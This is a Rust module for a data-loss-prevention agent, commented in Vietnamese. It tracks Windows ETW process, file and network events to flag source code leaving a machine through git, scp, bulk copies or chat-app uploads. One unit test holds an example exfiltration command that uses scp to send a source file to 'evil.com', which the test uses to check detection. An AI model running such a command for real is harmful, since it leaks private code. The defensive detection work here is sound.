//! Tương quan luồng ETW: cây tiến trình, ý định từ dòng lệnh, ứng dụng mở file rồi gửi đi. Chạy trên một
//! luồng và không chạm đĩa lâu; việc nặng chuyển cho `inspector`.

use std::{
    collections::{HashMap, HashSet, VecDeque},
    net::IpAddr,
    path::{Path, PathBuf},
    sync::{Arc, mpsc::Sender},
    time::{Duration, Instant},
};

use dlp_core::{
    cmdline::{self, Action},
    files,
    spool::Draft,
};
use dlp_platform::{
    etw::{Event, FileOp},
    sys::{self, DriveMap},
};
use serde_json::json;

use crate::{
    inspector::Job,
    policy::{App, Policies},
};

const FLOW_WINDOW: Duration = Duration::from_secs(120);
/// Chép một thư mục lớn có thể mất vài phút giữa lúc mở và lúc ghi.
const RECENT_READS: usize = 4;
const MAX_SOURCE_DIRS: usize = 16;
const ORIGIN_WINDOW: Duration = Duration::from_secs(600);
const BULK_WINDOW: Duration = Duration::from_secs(60);
const BULK_FILES: usize = 50;
/// File nhỏ hơn thì lưu lượng nền của ứng dụng chat đủ vượt 80% và sinh báo động giả.
const MIN_FLOW_FILE: u64 = 16 << 10;

struct Process {
    image: String,
    argv: Vec<String>,
    parent: u32,
    session: u32,
    app: Option<App>,
    /// Vài file nguồn, bí mật hoặc archive tiến trình này vừa mở, mới nhất ở cuối: cho biết thứ nó sắp ghi ra lấy từ
    /// kho nào. Phải nhớ hơn một file vì Windows báo mở file đích ngay trước khi báo tạo nó.
    recent: VecDeque<Read>,
    created: String,
    /// Các thư mục đã báo là nguồn của `created`. Chỉ báo file đầu tiên thì không đủ: PowerShell mở lại mô-đun
    /// `.psm1` của nó trước mỗi file nó nén.
    traced: Vec<PathBuf>,
}

struct Read {
    path: String,
    at: Instant,
    /// Do chính tiến trình này tạo ra. Là nguồn nếu sau đó nó tạo file khác (nén xong chép ra USB), không phải nguồn
    /// nếu nó chỉ đổi tên.
    own: bool,
}

struct Opened {
    path: String,
    size: u64,
    sent: u64,
    at: Instant,
}

struct Bulk {
    since: Instant,
    files: usize,
    reported: bool,
    sample: Vec<String>,
}

pub struct Engine {
    policy: Arc<Policies>,
    drives: DriveMap,
    processes: HashMap<u32, Process>,
    /// Gom theo tên chương trình: Electron mở file ở một tiến trình và gửi mạng ở tiến trình khác.
    opened: HashMap<String, Vec<Opened>>,
    bulk: HashMap<String, Bulk>,
    announced: HashSet<(u32, String)>,
    users: HashMap<u32, Option<String>>,
    jobs: Sender<Job>,
}

/// Lọc sớm trong callback ETW, trước khi cấp phát: đường dẫn ở dạng thiết bị NT.
pub fn want_file(op: FileOp, path: &str) -> bool {
    if op == FileOp::Delete {
        return false;
    }
    if op == FileOp::Open {
        return (files::is_source(path) || files::is_secret(path) || files::is_archive_name(path)) && !files::is_generated(path);
    }
    let lower = path.to_ascii_lowercase();
    const NOISE: &[&str] = &[
        r"\windows\", r"\program files", r"\programdata\", r"\$recycle.bin\", r"\system volume information\", r"\appdata\local\microsoft\", r"\appdata\local\google\",
        r"\appdata\local\packages\", r"\appdata\roaming\code\", r"\cache\", r"\code cache\", r"\cachestorage\", r"\indexeddb\", r"\local storage\", r"\crashpad\",
    ];
    // Trong .git chỉ cần một file để biết cả thư mục vừa được chép.
    let git = files::is_git_internal(&lower);
    !NOISE.iter().any(|n| lower.contains(n)) && !files::is_generated(&lower) && (!git || lower.ends_with(r"\.git\head"))
}

impl Engine {
    pub fn new(policy: Arc<Policies>, jobs: Sender<Job>) -> Engine {
        Engine {
            policy,
            drives: DriveMap::load(),
            processes: HashMap::new(),
            opened: HashMap::new(),
            bulk: HashMap::new(),
            announced: HashSet::new(),
            users: HashMap::new(),
            jobs,
        }
    }

    pub fn reload_drives(&mut self) {
        self.drives = DriveMap::load();
    }

    fn user(&mut self, session: u32) -> Option<String> {
        if session == 0 {
            return None;
        }
        self.users.entry(session).or_insert_with(|| sys::session_user(session)).clone()
    }

    pub fn on_event(&mut self, e: Event) -> Vec<Draft> {
        match e {
            Event::ProcessStart { pid, parent, session, image, command_line, running } => self.start(pid, parent, session, image, &command_line, running),
            Event::ProcessEnd { pid } => {
                self.processes.remove(&pid);
                Vec::new()
            }
            Event::Sent { pid, to, port, bytes } => self.sent(pid, to, port, bytes),
            Event::File { pid, op, path } => match self.drives.resolve(&path) {
                Some(p) => self.file(pid, op, p),
                None => Vec::new(),
            },
            Event::Dns { pid, name, .. } => {
                if let Some(p) = self.processes.get(&pid)
                    && matches!(p.app, Some(App::OtherBrowser | App::ManagedBrowser))
                {
                    let _ = self.jobs.send(Job::Dns { browser: cmdline::program(&p.image), managed: p.app == Some(App::ManagedBrowser), host: name });
                }
                Vec::new()
            }
        }
    }

    /// Dòng lệnh tổ tiên, gần nhất trước. Giới hạn độ sâu vì PID dùng lại có thể tạo vòng.
    fn ancestors(&self, mut pid: u32) -> Vec<(u32, Vec<String>)> {
        let mut out = Vec::new();
        while out.len() < 8
            && let Some(p) = self.processes.get(&pid)
        {
            out.push((pid, p.argv.clone()));
            pid = p.parent;
        }
        out
    }

    fn start(&mut self, pid: u32, parent: u32, session: u32, image: String, command_line: &str, running: bool) -> Vec<Draft> {
        let mut argv = cmdline::split(command_line);
        if argv.is_empty() {
            argv.push(image.clone());
        }
        let policy = self.policy.get();
        let app = policy.app(&image);
        let user = self.user(session);
        let chain = self.ancestors(parent);
        self.processes.insert(pid, Process { image: image.clone(), argv: argv.clone(), parent, session, app, recent: VecDeque::new(), created: String::new(), traced: Vec::new() });
        let mut out = Vec::new();

        if let Some(app @ (App::OtherBrowser | App::RemoteTool)) = app
            && self.announced.insert((session, cmdline::program(&image)))
        {
            let path = sys::image_path(pid);
            let (kind, details) = (
                if app == App::OtherBrowser { "process.unmanaged_browser" } else { "process.remote_tool" },
                json!({"process_name": image, "publisher": path.as_deref().and_then(sys::publisher), "path": path, "os_user": user}),
            );
            out.push(Draft::new(kind, "PROCESS", details));
        }
        if running {
            return out; // đã chạy từ trước, không phải hành động mới
        }
        let lines: Vec<_> = chain.iter().map(|(_, a)| a.clone()).collect();
        if let Some(action) = cmdline::classify(&image, &argv, &lines) {
            let base = json!({"process_name": image, "command_line": command_line, "os_user": user, "parent_process": chain.first().and_then(|(_, a)| a.first())});
            // Tiến trình git còn sống cho biết thư mục kho; con trực tiếp thường đứng cùng thư mục.
            let pids = std::iter::once(pid).chain(chain.iter().map(|(p, _)| *p)).collect();
            let git_dir = std::iter::once(&argv).chain(&lines).find_map(|a| cmdline::git_dir_override(a)).map(str::to_owned);
            match action {
                Action::Transfer { tool, dest } => {
                    let remote = cmdline::transfer_remote(&dest);
                    let mut d = base;
                    d["tool"] = json!(tool);
                    d["destination"] = json!(dest);
                    d["destination_host"] = json!(remote.as_ref().map(|r| &r.host));
                    d["destination_allowed"] = json!(remote.is_some_and(|r| r.allowed_by(&policy.transfer_hosts_allow)));
                    out.push(Draft::new("network.file_transfer", "NETWORK", d));
                }
                git => {
                    let _ = self.jobs.send(Job::Git { action: git, pids, git_dir, details: base });
                }
            }
        }
        out
    }

    fn sent(&mut self, pid: u32, to: IpAddr, port: u16, bytes: u32) -> Vec<Draft> {
        let Some(p) = self.processes.get(&pid).filter(|p| p.app == Some(App::Exfil)) else { return Vec::new() };
        let program = cmdline::program(&p.image);
        let session = p.session;
        let Some(list) = self.opened.get_mut(&program) else { return Vec::new() };
        list.retain(|o| o.at.elapsed() < FLOW_WINDOW);
        let mut done = Vec::new();
        list.retain_mut(|o| {
            o.sent += u64::from(bytes);
            let hit = o.sent * 10 >= o.size * 8;
            if hit {
                done.push((o.path.clone(), o.size, o.sent));
            }
            !hit
        });
        let user = self.user(session);
        for (path, size, sent) in done {
            let details = json!({"process_name": program, "path": path, "size_bytes": size, "bytes_sent": sent, "remote_ip": to.to_string(), "remote_port": port, "inferred": true, "os_user": user});
            let _ = self.jobs.send(Job::AppUpload { path, details });
        }
        Vec::new()
    }

    fn file(&mut self, pid: u32, op: FileOp, path: String) -> Vec<Draft> {
        let (program, app, session) = match self.processes.get(&pid) {
            Some(p) => (cmdline::program(&p.image), p.app, p.session),
            None => (String::from("unknown"), None, 0),
        };
        if op == FileOp::Open {
            if let Some(p) = self.processes.get_mut(&pid) {
                let own = p.created == path || p.recent.iter().any(|r| r.own && r.path == path);
                p.recent.retain(|r| r.path != path);
                if p.recent.len() == RECENT_READS {
                    p.recent.pop_front();
                }
                p.recent.push_back(Read { path: path.clone(), at: Instant::now(), own });
                let dir = Path::new(&path).parent().unwrap_or(Path::new(""));
                if !own && !p.created.is_empty() && p.traced.len() < MAX_SOURCE_DIRS && !p.traced.iter().any(|d| d == dir) {
                    p.traced.push(dir.to_owned());
                    let _ = self.jobs.send(Job::ReadAfter { path: p.created.clone(), source: path.clone() });
                }
            }
            if matches!(app, Some(App::ManagedBrowser | App::OtherBrowser)) {
                let _ = self.jobs.send(Job::Opened { path });
                return Vec::new();
            }
            if app == Some(App::Exfil)
                && let Ok(size) = std::fs::metadata(&path).map(|m| m.len())
                && size >= MIN_FLOW_FILE
            {
                let list = self.opened.entry(program).or_default();
                if !list.iter().any(|o| o.path == path) && list.len() < 200 {
                    list.push(Opened { path, size, sent: 0, at: Instant::now() });
                }
            }
            return Vec::new();
        }
        let origin = self.processes.get_mut(&pid).and_then(|p| {
            p.created.clone_from(&path);
            p.traced.clear();
            let from = p.recent.iter().rev().find(|r| r.path != path && r.at.elapsed() < ORIGIN_WINDOW && (op == FileOp::Create || !r.own)).map(|r| r.path.clone());
            p.recent.retain(|r| r.path != path);
            from
        });
        let mut out = Vec::new();
        let user = self.user(session);
        if op == FileOp::Create && files::is_source(&path) && !self.policy.get().in_workspace(&path) && !files::is_git_internal(&path) {
            let b = self.bulk.entry(program.clone()).or_insert_with(|| Bulk { since: Instant::now(), files: 0, reported: false, sample: Vec::new() });
            if b.since.elapsed() > BULK_WINDOW {
                *b = Bulk { since: Instant::now(), files: 0, reported: false, sample: Vec::new() };
            }
            b.files += 1;
            if b.sample.len() < 5 {
                b.sample.push(path.clone());
            }
            if b.files >= BULK_FILES && !b.reported {
                b.reported = true;
                out.push(Draft::new("file.bulk_copy", "FILE", json!({"process_name": program, "source_file_count_at_least": BULK_FILES, "window_s": BULK_WINDOW.as_secs(), "sample_paths": b.sample, "os_user": user})));
            }
        }
        let _ = self.jobs.send(Job::File { path, renamed: op == FileOp::Rename, process: program, user, origin });
        out
    }

    /// Dọn trạng thái; gọi khoảng mỗi phút.
    pub fn tick(&mut self) {
        self.opened.retain(|_, l| {
            l.retain(|o| o.at.elapsed() < FLOW_WINDOW);
            !l.is_empty()
        });
        self.bulk.retain(|_, b| b.since.elapsed() < BULK_WINDOW);
        self.users.clear();
    }
}

#[cfg(test)]
mod tests {
    use std::sync::mpsc;

    use super::*;
    use crate::policy::Policy;

    fn engine() -> (Engine, mpsc::Receiver<Job>) {
        let (tx, rx) = mpsc::channel();
        (Engine::new(Policies::fixed(Policy::load(Path::new("khong-co")).unwrap()), tx), rx)
    }

    fn start(pid: u32, parent: u32, image: &str, command_line: &str) -> Event {
        Event::ProcessStart { pid, parent, session: 0, image: image.into(), command_line: command_line.into(), running: false }
    }

    #[test]
    fn follows_git_process_tree() {
        let (mut e, jobs) = engine();
        for (pid, parent, line) in [(1, 0, "git.exe push origin main"), (2, 1, "git.exe remote-https origin https://github.com/a/b"), (3, 2, "git-remote-https origin https://github.com/a/b")] {
            assert!(e.on_event(start(pid, parent, line.split(' ').next().unwrap(), line)).is_empty());
        }
        e.on_event(start(4, 0, "git.exe", "git.exe fetch"));
        e.on_event(start(5, 4, "git-remote-https.exe", "git-remote-https origin https://github.com/a/b"));
        let got: Vec<_> = jobs.try_iter().collect();
        assert_eq!(got.len(), 2, "remote-https xuất hiện hai lần cho một push, inspector gộp lại; fetch không tính");
        assert!(got.iter().all(|j| matches!(j, Job::Git { action: Action::GitPush { url }, .. } if url == "https://github.com/a/b")));
    }

    #[test]
    fn links_opened_file_to_bytes_sent_by_sibling_process() {
        let (mut e, jobs) = engine();
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("a.zip");
        std::fs::write(&path, vec![1; 100_000]).unwrap();
        e.on_event(start(10, 0, "Telegram.exe", "Telegram.exe"));
        e.on_event(start(11, 10, "Telegram.exe", "Telegram.exe --net"));
        e.file(10, FileOp::Open, path.to_string_lossy().into_owned());
        let send = |bytes| Event::Sent { pid: 11, to: IpAddr::from([1, 1, 1, 1]), port: 443, bytes };
        e.on_event(send(70_000));
        assert!(jobs.try_recv().is_err());
        e.on_event(send(12_000));
        assert!(matches!(jobs.try_recv(), Ok(Job::AppUpload { .. })));
        e.on_event(send(500_000));
        assert!(jobs.try_recv().is_err(), "chỉ báo một lần");
    }

    #[test]
    fn copied_file_remembers_where_it_came_from() {
        let (mut e, jobs) = engine();
        e.on_event(start(1, 0, "explorer.exe", "explorer.exe"));
        for n in ["a.rs", "b.rs"] {
            e.file(1, FileOp::Open, format!(r"D:\src\core\{n}"));
            e.file(1, FileOp::Create, format!(r"E:\{n}"));
            e.file(1, FileOp::Open, format!(r"E:\{n}"));
        }
        let origins: Vec<_> = jobs.try_iter().filter_map(|j| if let Job::File { origin, .. } = j { origin } else { None }).collect();
        assert_eq!(origins, [r"D:\src\core\a.rs", r"D:\src\core\b.rs"]);
    }

    #[test]
    fn copying_a_file_the_same_process_just_made() {
        let (mut e, jobs) = engine();
        e.on_event(start(1, 0, "powershell.exe", "powershell.exe"));
        e.file(1, FileOp::Open, r"D:\src\core\a.rs".into());
        e.file(1, FileOp::Create, r"C:\tam\ma.tmp".into());
        e.file(1, FileOp::Open, r"C:\tam\ma.tmp".into());
        e.file(1, FileOp::Rename, r"C:\tam\ma.zip".into());
        for path in [r"C:\tam\ma.zip", r"E:\ma.zip", r"C:\tam\ma.zip", r"E:\ma.zip"] {
            e.file(1, FileOp::Open, path.into());
        }
        e.file(1, FileOp::Create, r"E:\ma.zip".into());
        let origins: Vec<_> = jobs.try_iter().filter_map(|j| if let Job::File { origin, .. } = j { origin } else { None }).collect();
        assert_eq!(origins, [r"D:\src\core\a.rs", r"D:\src\core\a.rs", r"C:\tam\ma.zip"]);
    }

    #[test]
    fn archive_learns_its_source_after_creation() {
        let (mut e, jobs) = engine();
        e.on_event(start(1, 0, "powershell.exe", "powershell.exe"));
        e.file(1, FileOp::Create, r"C:\tam\ma.zip".into());
        let module = r"C:\Windows\System32\WindowsPowerShell\v1.0\Modules\Microsoft.PowerShell.Archive\Microsoft.PowerShell.Archive.psm1";
        for n in ["a.rs", "b.rs"] {
            e.file(1, FileOp::Open, module.into());
            e.file(1, FileOp::Open, format!(r"D:\src\core\{n}"));
        }
        let told: Vec<_> = jobs.try_iter().filter_map(|j| if let Job::ReadAfter { path, source } = j { Some((path, source)) } else { None }).collect();
        assert_eq!(told, [module, r"D:\src\core\a.rs"].map(|s| (r"C:\tam\ma.zip".to_owned(), s.to_owned())));
    }

    #[test]
    fn reports_transfers_and_bulk_copy_once() {
        let (mut e, _jobs) = engine();
        let out = e.on_event(start(1, 0, "scp.exe", r"scp D:\src\a.rs me@evil.com:/tmp"));
        assert_eq!((&out[0].details["destination_host"], &out[0].details["destination_allowed"]), (&json!("evil.com"), &json!(false)));
        let n: usize = (0..200).map(|i| e.file(1, FileOp::Create, format!(r"E:\x\{i}.rs")).len()).sum();
        assert_eq!(n, 1);
        assert_eq!((0..200).map(|i| e.file(1, FileOp::Create, format!(r"D:\src\{i}.rs")).len()).sum::<usize>(), 0);
    }

    #[test]
    fn filters_noise_early() {
        let p = r"\Device\HarddiskVolume3\";
        for noisy in [r"src\p\target\debug\a.rs", r"Windows\Temp\a.zip", r"src\p\.git\objects\ab\cd", r"Users\d\AppData\Local\Google\Chrome\x"] {
            assert!(!want_file(FileOp::Create, &format!("{p}{noisy}")), "{noisy}");
        }
        for useful in [r"Temp\anh.jpg", r"Users\d\AppData\Local\Temp\a.zip", r"x\.git\HEAD"] {
            assert!(want_file(FileOp::Create, &format!("{p}{useful}")), "{useful}");
        }
        assert!(want_file(FileOp::Open, r"\Device\X\a.rs") && !want_file(FileOp::Open, r"\Device\X\a.dll"));
    }
}
